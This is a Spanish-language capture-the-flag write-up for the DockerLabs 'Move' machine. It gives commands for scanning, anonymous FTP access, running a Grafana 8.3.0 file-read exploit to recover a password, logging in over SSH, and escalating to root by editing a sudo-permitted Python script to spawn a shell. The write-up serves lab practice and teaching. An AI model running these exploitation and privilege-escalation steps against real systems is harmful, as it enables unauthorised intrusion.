# 🕵️ Writeup — *Move* (DockerLabs)

## 1) Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Puertos:**  
- `21/tcp (FTP)`  
- `22/tcp (SSH)`  
- `80/tcp (HTTP)`  
- `3000/tcp (HTTP)`  

---

## 2) Enumeración — FTP
Se permite acceso anónimo:
```bash
ftp 172.17.0.2
```
Dentro se encuentra la carpeta `mantenimiento/` con un archivo **KeePass** que se descarga.  

---

## 3) Enumeración — Web (80)
En `80/tcp` solo se muestra la página por defecto de Apache.  
Se usa Gobuster:
```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```
**Resultado:** `/maintenance.html`  
Contenido:
```
Website under maintenance, access is in /tmp/pass.txt
```

El archivo no es accesible directamente desde el navegador.

---

## 4) Enumeración — Grafana (3000)
Accediendo a `http://172.17.0.2:3000` aparece pantalla de login de **Grafana**.  
Se identifica la versión: **v8.3.0**.  

Se clona exploit LFI para esta versión:
```bash
git clone https://github.com/Shinkirou789/Grafana-8-8.30-LFI-exploit.git
cd Grafana-8-8.30-LFI-exploit
chmod 0700 grafana_8_30.sh
```

Se ejecuta para leer `/tmp/pass.txt`:
```bash
./grafana_8_30.sh /tmp/pass.txt 172.17.0.2:3000
```

**Resultado:** `t9sH76gpQ82UFeZ3GXZS`

---

## 5) Acceso inicial
Se utiliza la contraseña obtenida en el archivo KeePass:  
Usuario: **freddy**  
Pass: **t9sH76gpQ82UFeZ3GXZS**

```bash
ssh freddy@172.17.0.2
```

---

## 6) Privilegios
Se revisan permisos:
```bash
sudo -l
```
**Resultado:**
```
User freddy may run the following commands on 8ada9f5623e5:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/maintenance.py
```

---

## 7) Escalada
Se edita `/opt/maintenance.py` agregando:
```python
import os
os.system("/bin/bash")
```

Ejecutar con sudo:
```bash
sudo /usr/bin/python3 /opt/maintenance.py
```

---

## 8) Verificación
```bash
whoami
id
```
**Salida esperada:**
```
root
uid=0(root) gid=0(root) groups=0(root)
```
